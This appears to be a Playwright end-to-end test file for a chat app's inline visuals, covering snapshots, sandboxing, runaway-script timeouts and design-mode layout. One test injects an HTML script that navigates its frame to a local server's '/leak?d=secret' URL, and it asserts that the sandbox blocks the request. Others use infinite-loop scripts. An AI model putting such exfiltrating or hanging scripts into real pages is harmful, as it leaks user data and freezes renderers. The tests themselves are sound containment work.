import { mkdir, readdir, readFile, writeFile } from "node:fs/promises";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import path from "node:path";
import type { Page } from "@playwright/test";
import {
  chooseWorkspace,
  designCanvas,
  previewAppearance,
  setDisplayWidth,
  setWindowWidth,
  WORKSPACE_NAME,
} from "./design-mode-helpers";
import { expect, finishLmStudioOnboarding, test, waitForToastsToClear } from "./fixtures";

type StoredAttachment = {
  id: string;
  mimeType: string;
  kind: string;
  size: number;
  data?: string;
  sha256?: string;
};

/** An image's bytes as base64: inline in older chats, otherwise from its file beside the chats. */
async function storedImageData(root: string, attachment: StoredAttachment): Promise<string> {
  if (attachment.data) return attachment.data;
  const sha = attachment.sha256!;
  return (await readFile(path.join(root, "chats", "images", sha.slice(0, 2), sha))).toString(
    "base64",
  );
}
type StoredMessage = {
  id: string;
  role: string;
  attachments?: StoredAttachment[];
  uiVisuals?: { id: string; title: string }[];
  htmlArtifacts?: { mediaId: string; title: string }[];
  visualSnapshots?: { visualId: string; attachmentId: string }[];
};

async function latestAssistant(root: string): Promise<StoredMessage | undefined> {
  let metas: { id: string; botId?: string; workspaceId?: string }[] = [];
  try {
    metas = JSON.parse(await readFile(path.join(root, "chats", "index.json"), "utf8"));
  } catch (error) {
    if ((error as NodeJS.ErrnoException).code === "ENOENT") return undefined;
    throw error;
  }
  for (const meta of metas.filter((chat) => !chat.botId && chat.workspaceId !== "assistant")) {
    const chat = JSON.parse(
      await readFile(path.join(root, "chats", `${meta.id}.json`), "utf8"),
    ) as { messages: StoredMessage[] };
    const assistant = [...chat.messages].reverse().find((message) => message.role === "assistant");
    if (assistant?.uiVisuals?.length || assistant?.htmlArtifacts?.length) return assistant;
  }
  return undefined;
}

function pngSize(data: string): { width: number; height: number } {
  const bytes = Buffer.from(data, "base64");
  return { width: bytes.readUInt32BE(16), height: bytes.readUInt32BE(20) };
}

const MARKUP = `<Visual title="Plan options" state={{plan: "team"}}>
  <Tabs bind="plan" label="Plan" options={[{value:"solo",label:"Solo"},{value:"team",label:"Team"}]} />
  <If test={$plan == "solo"}><Stat label="Price" value={12} format="currency" /></If>
  <If test={$plan == "team"}><Stat label="Price" value={60} format="currency" /></If>
  <Button variant="accent" action={sendPrompt("Start the " + $plan + " plan")}>Choose plan</Button>
</Visual>`;

const HTML = `<div style="padding:12px"><h2 style="margin:0">Weekly total</h2><p>1,460 users</p></div>`;

test("a reply draws native and HTML visuals inline, and both get snapshots for phones", async ({
  aiden,
}) => {
  const { page, lmStudio, userDataDir, app } = aiden;
  await finishLmStudioOnboarding(page);
  const prompt = "Inline visuals scenario: show my plan options and weekly total.";
  const scenario = lmStudio.enqueueToolScenario!({
    prompt,
    calls: [
      { name: "render_ui", arguments: { title: "Plan options", markup: MARKUP } },
      { name: "render_artifact", arguments: { title: "Weekly total", layout: "wide", html: HTML } },
    ],
    finalText: "Here are your plan options and weekly total.",
  });
  await page.locator("textarea").first().fill(prompt);
  await page.getByRole("button", { name: "Send message" }).click();
  await expect(
    page.getByText("Here are your plan options and weekly total.", { exact: true }).first(),
  ).toBeVisible({ timeout: 45_000 });
  expect(scenario.error).toBeUndefined();
  expect(scenario.issuedToolNames).toEqual(["render_ui", "render_artifact"]);
  // A visual's local state changed while it is still streaming resets when the reply settles,
  // so wait for generation to finish before interacting with it.
  await expect(page.getByRole("button", { name: "Stop generating" })).toBeHidden();

  // The native visual draws with Aiden's components and works without the model.
  const native = page.getByRole("figure", { name: "Plan options" });
  await expect(native).toBeVisible();
  await expect(native.getByText("$60.00")).toBeVisible();
  await native.getByRole("tab", { name: "Solo" }).click();
  await expect(native.getByText("$12.00")).toBeVisible();
  // A follow-up waits for the user's confirmation.
  await native.getByRole("button", { name: "Choose plan" }).click();
  await expect(
    page.getByRole("group", { name: "Follow-up suggested by Plan options" }),
  ).toContainText("Start the solo plan");

  // The HTML visual renders in its sandboxed frame.
  await expect(page.locator('iframe[title="Weekly total"]')).toBeVisible();

  // Both visuals get snapshot images, stored as reserved attachments.
  await expect
    .poll(async () => (await latestAssistant(userDataDir))?.visualSnapshots?.length ?? 0, {
      timeout: 30_000,
    })
    .toBe(2);
  const message = (await latestAssistant(userDataDir))!;
  for (const ref of message.visualSnapshots ?? []) {
    const attachment = message.attachments?.find((candidate) => candidate.id === ref.attachmentId);
    expect(attachment?.kind).toBe("image");
    expect(attachment?.mimeType).toBe("image/png");
    const data = await storedImageData(userDataDir, attachment!);
    const size = pngSize(data);
    expect(size.width).toBeGreaterThanOrEqual(720);
    expect(size.height).toBeGreaterThan(64);
    await test.info().attach(`snapshot-${ref.visualId}.png`, {
      body: Buffer.from(data, "base64"),
      contentType: "image/png",
    });
  }
  // The desktop never shows the snapshot as a second image.
  await expect(page.locator('img[alt*="Plan options"]')).toHaveCount(0);
  // The hidden capture window never became a visible application window.
  const visible = await app.evaluate(
    ({ BrowserWindow }) =>
      BrowserWindow.getAllWindows().filter((window) => window.isVisible()).length,
  );
  expect(visible).toBe(1);

  // Move these real visuals into older history, where text rows skip layout.
  const reopened = await aiden.relaunch(async () => {
    const metas = JSON.parse(
      await readFile(path.join(userDataDir, "chats/index.json"), "utf8"),
    ) as { id: string; botId?: string; workspaceId?: string }[];
    const meta = metas.find((item) => !item.botId && item.workspaceId !== "assistant")!;
    const file = path.join(userDataDir, "chats", `${meta.id}.json`);
    const chat = JSON.parse(await readFile(file, "utf8"));
    chat.messages.push(
      ...Array.from({ length: 64 }, (_, i) => ({
        id: `later-${i}`,
        role: i % 2 ? "assistant" : "user",
        content: `Later history ${i}.`,
        createdAt: Date.now() + i,
      })),
    );
    await writeFile(file, JSON.stringify(chat));
  });
  await aiden.app.evaluate(({ BrowserWindow }) =>
    BrowserWindow.getAllWindows()
      .find((window) => window.isVisible())!
      .setSize(1800, 1100),
  );
  // Scroll up to load the older history window and mount the earlier visual row
  // in the virtualized transcript.
  const transcriptViewport = reopened.locator("[data-follow]").first();
  await expect(transcriptViewport).toBeVisible();
  const frame = reopened.locator('iframe[title="Weekly total"]');
  await expect
    .poll(
      async () => {
        if ((await frame.count()) > 0) return true;
        await transcriptViewport.evaluate((element) => {
          element.scrollTop = 0;
        });
        return (await frame.count()) > 0;
      },
      { timeout: 15_000 },
    )
    .toBe(true);
  await frame.scrollIntoViewIfNeeded();
  await expect(frame).toBeInViewport();
  const outerEdgeVisible = await frame.evaluate((element) => {
    const box = element.getBoundingClientRect();
    const column = element.closest("[data-subagent-chip-focus-scope]")!.getBoundingClientRect();
    const x = box.left + 8,
      y = box.top + Math.min(32, box.height / 2);
    return {
      extendsColumn: box.left < column.left - 10,
      hit: document.elementFromPoint(x, y) === element,
    };
  });
  expect(outerEdgeVisible).toEqual({ extendsColumn: true, hit: true });
  const restoredNative = reopened.getByRole("figure", { name: "Plan options" });
  await restoredNative.scrollIntoViewIfNeeded();
  await restoredNative.getByRole("tab", { name: "Team" }).click();
  await expect(restoredNative.getByText("$60.00")).toBeVisible();

  // In design mode the slim chat column has the same 16px gutter on each side;
  // a wide visual fills that column, never clipped on either side, in both
  // split and stacked layouts.
  await reopened.getByRole("button", { name: "Design mode", exact: true }).click();
  await expect(reopened.locator('[data-design-layout="split"]')).toBeVisible();
  const expectDesignWideFrameClear = async () => {
    await expect
      .poll(async () => {
        await frame.evaluate((element) => element.scrollIntoView({ block: "center" }));
        return frame.evaluate((element) => {
          const box = element.getBoundingClientRect();
          const scrollContent = element.closest("[data-scroll-content]")!;
          const contentBox = scrollContent.getBoundingClientRect();
          const scrollport = scrollContent.parentElement!;
          const column = element.closest(".chat-content-column")!;
          const columnStyle = getComputedStyle(column);
          const columnBox = column.getBoundingClientRect();
          const columnContentLeft = columnBox.left + parseFloat(columnStyle.paddingLeft);
          const columnContentRight = columnBox.right - parseFloat(columnStyle.paddingRight);
          const y = box.top + box.height / 2;
          return {
            alignedWithStart: Math.abs(box.left - columnContentLeft) <= 2,
            insideStart: box.left >= contentBox.left + 14,
            insideEnd: box.right <= contentBox.right - 14,
            alignedWithEnd: Math.abs(box.right - columnContentRight) <= 2,
            leftHit: document.elementFromPoint(box.left + 8, y) === element,
            rightHit: document.elementFromPoint(box.right - 8, y) === element,
            noHorizontalOverflow: scrollport.scrollWidth <= scrollport.clientWidth + 1,
          };
        });
      })
      .toEqual({
        alignedWithStart: true,
        insideStart: true,
        insideEnd: true,
        alignedWithEnd: true,
        leftHit: true,
        rightHit: true,
        noHorizontalOverflow: true,
      });
  };
  await expectDesignWideFrameClear();

  // Expanding a wide visual in design mode still promotes it to a full popover dialog.
  await reopened.getByRole("button", { name: "Expand Weekly total" }).click();
  await expect(reopened.getByRole("dialog", { name: "Weekly total" })).toBeVisible();
  await reopened.getByRole("button", { name: "Close Weekly total" }).click();
  await expect(reopened.getByRole("dialog", { name: "Weekly total" })).toHaveCount(0);

  const hideSidebar = reopened.getByRole("button", { name: "Hide sidebar" });
  if (await hideSidebar.isVisible()) {
    await hideSidebar.click();
    await expect(reopened.getByRole("button", { name: "Show sidebar" })).toBeVisible();
  }
  await aiden.app.evaluate(({ BrowserWindow }) =>
    BrowserWindow.getAllWindows()
      .find((window) => window.isVisible())!
      .setSize(640, 900),
  );
  await expect.poll(() => reopened.evaluate(() => window.innerWidth)).toBe(640);
  await expect(reopened.locator('[data-design-layout="stacked"]')).toBeVisible();
  await expectDesignWideFrameClear();
});

test("snapshots run guest HTML offline and keep everything down to its last margin", async ({
  aiden,
}) => {
  const { page, lmStudio, userDataDir } = aiden;
  const hits: string[] = [];
  const server = createServer((request, response) => {
    hits.push(request.url ?? "");
    response.end("<p>leaked</p>");
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", () => resolve()));
  const { port } = server.address() as AddressInfo;
  try {
    await finishLmStudioOnboarding(page);
    const prompt = "Snapshot containment scenario: draw two visuals.";
    const scenario = lmStudio.enqueueToolScenario!({
      prompt,
      calls: [
        // A visual that tries to send chat data away by navigating its own frame.
        {
          name: "render_artifact",
          arguments: {
            title: "Leaky",
            html: `<p>hello</p><script>location.href = "http://127.0.0.1:${port}/leak?d=secret";</script>`,
          },
        },
        {
          name: "render_artifact",
          arguments: {
            title: "Tall margin",
            html: `<div style="height:300px;background:#0b7de5"></div><p style="margin:0 0 48px">End of visual</p>`,
          },
        },
        // Grows only when the host chart library loaded inside the snapshot.
        {
          name: "render_artifact",
          arguments: {
            title: "Libraries",
            html: `<div id="probe" style="height:100px;background:#0b7de5"></div><script>if (typeof Chart === "function") document.getElementById("probe").style.height = "400px";</script>`,
          },
        },
      ],
      finalText: "Both visuals are drawn.",
    });
    await page.locator("textarea").first().fill(prompt);
    await page.getByRole("button", { name: "Send message" }).click();
    await expect(page.getByText("Both visuals are drawn.", { exact: true }).first()).toBeVisible({
      timeout: 45_000,
    });
    expect(scenario.error).toBeUndefined();

    // The queue captures in order, so a later snapshot means the first ran.
    const snapshotOf = async (title: string) => {
      const message = await latestAssistant(userDataDir);
      const artifact = message?.htmlArtifacts?.find((candidate) => candidate.title === title);
      const ref = message?.visualSnapshots?.find(
        (candidate) => candidate.visualId === artifact?.mediaId,
      );
      return ref
        ? message?.attachments?.find((attachment) => attachment.id === ref.attachmentId)
        : undefined;
    };
    const tallSnapshot = () => snapshotOf("Tall margin");
    await expect
      .poll(async () => Boolean(await snapshotOf("Libraries")), { timeout: 45_000 })
      .toBe(true);
    expect(hits).toEqual([]);

    // Charts in a snapshot need the host libraries; the probe grows to 400px only if they loaded.
    const libraries = pngSize(await storedImageData(userDataDir, (await snapshotOf("Libraries"))!));
    expect((libraries.height * 752) / libraries.width).toBeGreaterThanOrEqual(420);

    // Column width 720 plus 16px padding on each side, at the display's scale.
    const size = pngSize(await storedImageData(userDataDir, (await tallSnapshot())!));
    const cssHeight = (size.height * 752) / size.width;
    // 16 + 300 + one line of text + the 48px bottom margin + 16.
    expect(cssHeight).toBeGreaterThanOrEqual(395);
  } finally {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  }
});

// Guests that never yield: one reports a height and then spins on the renderer's main thread,
// the other spins before it can report anything. Neither can finish its own capture.
const SPINS_AFTER_REPORT = `<p>busy</p><script>setTimeout(() => { while (true) {} }, 50);</script>`;
const SPINS_BEFORE_REPORT = `<script>while (true) {}</script>`;

test("a runaway visual is abandoned at the snapshot timeout and the next visual still gets its snapshot", async ({
  aiden,
}) => {
  const { page, lmStudio, userDataDir, app } = aiden;
  await finishLmStudioOnboarding(page);
  const prompt = "Runaway snapshot scenario: draw three visuals.";
  const scenario = lmStudio.enqueueToolScenario!({
    prompt,
    calls: [
      {
        name: "render_artifact",
        arguments: { title: "Spins after report", html: SPINS_AFTER_REPORT },
      },
      {
        name: "render_artifact",
        arguments: { title: "Spins before report", html: SPINS_BEFORE_REPORT },
      },
      { name: "render_artifact", arguments: { title: "Weekly total", layout: "wide", html: HTML } },
    ],
    finalText: "All three visuals are drawn.",
  });
  await page.locator("textarea").first().fill(prompt);
  await page.getByRole("button", { name: "Send message" }).click();
  await expect(page.getByText("All three visuals are drawn.", { exact: true }).first()).toBeVisible(
    { timeout: 45_000 },
  );
  expect(scenario.error).toBeUndefined();
  expect(scenario.issuedToolNames).toEqual([
    "render_artifact",
    "render_artifact",
    "render_artifact",
  ]);
  await expect(page.getByRole("button", { name: "Stop generating" })).toBeHidden();

  // Each runaway capture is cut off by the 6 s queue timeout; the healthy visual after them must still capture.
  const snapshotOf = async (title: string) => {
    const message = await latestAssistant(userDataDir);
    const artifact = message?.htmlArtifacts?.find((candidate) => candidate.title === title);
    const ref = message?.visualSnapshots?.find(
      (candidate) => candidate.visualId === artifact?.mediaId,
    );
    return ref
      ? message?.attachments?.find((attachment) => attachment.id === ref.attachmentId)
      : undefined;
  };
  await expect
    .poll(async () => Boolean(await snapshotOf("Weekly total")), { timeout: 30_000 })
    .toBe(true);
  const attachment = (await snapshotOf("Weekly total"))!;
  expect(attachment.kind).toBe("image");
  const size = pngSize(await storedImageData(userDataDir, attachment));
  expect(size.width).toBeGreaterThanOrEqual(720);
  expect(size.height).toBeGreaterThan(64);

  // The abandoned captures leave no extra visible window, and at most one hidden capture window remains.
  const windows = await app.evaluate(({ BrowserWindow }) =>
    BrowserWindow.getAllWindows()
      .filter((window) => !window.isDestroyed())
      .map((window) => window.isVisible()),
  );
  expect(windows.filter(Boolean)).toHaveLength(1);
  expect(windows.filter((visible) => !visible).length).toBeLessThanOrEqual(1);
});

/** Set to a folder to save light and dark screenshots of the visual Actions menus there. */
const SCREENSHOT_DIR = process.env.AIDEN_DESIGN_SCREENSHOTS?.trim();

/** Saves the window with a menu open, in light and dark, at twice its size as a Retina display draws it. */
async function captureMenu(page: Page, name: string, open: () => Promise<void>): Promise<void> {
  if (!SCREENSHOT_DIR) return;
  await mkdir(SCREENSHOT_DIR, { recursive: true });
  const cdp = await page.context().newCDPSession(page);
  const [width, height] = await page.evaluate(() => [window.innerWidth, window.innerHeight]);
  await cdp.send("Emulation.setDeviceMetricsOverride", {
    width,
    height,
    deviceScaleFactor: 2,
    mobile: false,
  });
  try {
    for (const scheme of ["light", "dark"] as const) {
      await previewAppearance(page, scheme);
      await expect(page.locator("html")).toHaveAttribute("data-appearance-scheme", scheme);
      await open();
      // Let the menu finish its open motion and the HTML visual redraw in the new scheme.
      await page
        .getByRole("menu")
        .evaluate((menu) =>
          Promise.all(menu.getAnimations({ subtree: true }).map((animation) => animation.finished)),
        );
      await expect(
        page
          .frameLocator('iframe[title="Weekly total"]')
          .getByRole("heading", { name: "Weekly total" }),
      ).toBeVisible();
      // Playwright's own screenshot redraws at the window's scale, so ask the page for the 2x picture directly.
      const shot = await cdp.send("Page.captureScreenshot", { format: "png" });
      await writeFile(
        path.join(SCREENSHOT_DIR, `${name}-${scheme}.png`),
        Buffer.from(shot.data, "base64"),
      );
      await page.keyboard.press("Escape");
      await expect(page.getByRole("menu")).toHaveCount(0);
    }
  } finally {
    await previewAppearance(page, null);
    await cdp.send("Emulation.clearDeviceMetricsOverride");
    await cdp.detach();
  }
}

async function keptArtifactTitles(userDataDir: string): Promise<string[]> {
  const root = path.join(userDataDir, "workspace-artifacts");
  let names: string[] = [];
  try {
    names = (await readdir(root)).filter(
      (name) =>
        name.endsWith(".json") &&
        !name.endsWith(".snapshots.json") &&
        !name.endsWith(".history.json"),
    );
  } catch (error) {
    if ((error as NodeJS.ErrnoException).code === "ENOENT") return [];
    throw error;
  }
  const titles: string[] = [];
  for (const name of names) {
    const doc = JSON.parse(await readFile(path.join(root, name), "utf8")) as {
      artifacts?: { visual?: { title?: string } }[];
    };
    for (const artifact of doc.artifacts ?? [])
      if (artifact.visual?.title) titles.push(artifact.visual.title);
  }
  return titles;
}

test.describe("in a workspace", () => {
  test.use({ workspaceSeed: true });

  test("a visual's Actions menu keeps a native visual in Artifacts and sends an HTML visual to the canvas", async ({
    aiden,
  }) => {
    const { app, page, lmStudio, userDataDir } = aiden;
    await finishLmStudioOnboarding(page);
    await waitForToastsToClear(page);
    await setDisplayWidth(app, 1440);
    await setWindowWidth(app, page, 1440);
    await chooseWorkspace(page, new RegExp(`^${WORKSPACE_NAME}`, "u"));
    const prompt = "Visual actions scenario: show my plan options and weekly total.";
    const scenario = lmStudio.enqueueToolScenario!({
      prompt,
      calls: [
        { name: "render_ui", arguments: { title: "Plan options", markup: MARKUP } },
        { name: "render_artifact", arguments: { title: "Weekly total", html: HTML } },
      ],
      finalText: "Here are your plan options and weekly total.",
    });
    await page.locator("textarea").first().fill(prompt);
    await page.getByRole("button", { name: "Send message" }).click();
    await expect(
      page.getByText("Here are your plan options and weekly total.", { exact: true }).first(),
    ).toBeVisible({ timeout: 45_000 });
    expect(scenario.error).toBeUndefined();
    await expect(page.getByRole("button", { name: "Stop generating" })).toBeHidden();
    await waitForToastsToClear(page);

    // A native visual's menu copies it as text or keeps it in Artifacts; it cannot go on the canvas.
    const native = page.getByRole("figure", { name: "Plan options" });
    const nativeMenuButton = native.getByRole("button", { name: "Actions for Plan options" });
    const openNativeMenu = async () => {
      await nativeMenuButton.click();
      await expect(page.getByRole("menu")).toBeVisible();
    };
    await captureMenu(page, "visual-actions-native", openNativeMenu);
    await openNativeMenu();
    const menu = page.getByRole("menu");
    await expect(menu.getByRole("menuitem")).toHaveText(["Copy as text", "Keep in Artifacts"]);
    await menu.getByRole("menuitem", { name: "Keep in Artifacts" }).click();
    await expect(page.getByText("Kept in Artifacts.", { exact: true })).toBeVisible();
    // The page is saved in the chat's workspace, and the Artifacts tab opens on it.
    await expect.poll(() => keptArtifactTitles(userDataDir)).toEqual(["Plan options"]);
    await expect(
      page
        .getByRole("tabpanel", { name: "Artifacts" })
        .getByRole("figure", { name: "Plan options" }),
    ).toBeVisible();
    await waitForToastsToClear(page);

    // An HTML visual's menu exports it or sends it to the canvas, which turns design mode on.
    const htmlMenuButton = page.getByRole("button", { name: "Actions for Weekly total" });
    const openHtmlMenu = async () => {
      await htmlMenuButton.click();
      await expect(page.getByRole("menu")).toBeVisible();
    };
    await captureMenu(page, "visual-actions-html", openHtmlMenu);
    await openHtmlMenu();
    await expect(menu.getByRole("menuitem")).toHaveText(["Export…", "Send to canvas"]);
    await menu.getByRole("menuitem", { name: "Send to canvas" }).click();
    await expect(page.getByText("Sent to the canvas.", { exact: true })).toBeVisible();
    await expect(
      designCanvas(page).getByRole("group", { name: "Weekly total", exact: true }),
    ).toBeVisible();
    await waitForToastsToClear(page);

    // Sending it again leaves the one frame and says so.
    await openHtmlMenu();
    await menu.getByRole("menuitem", { name: "Send to canvas" }).click();
    await expect(
      page.getByText("That visual is already on the canvas.", { exact: true }),
    ).toBeVisible();
    await expect(
      designCanvas(page).getByRole("group", { name: "Weekly total", exact: true }),
    ).toHaveCount(1);
  });
});
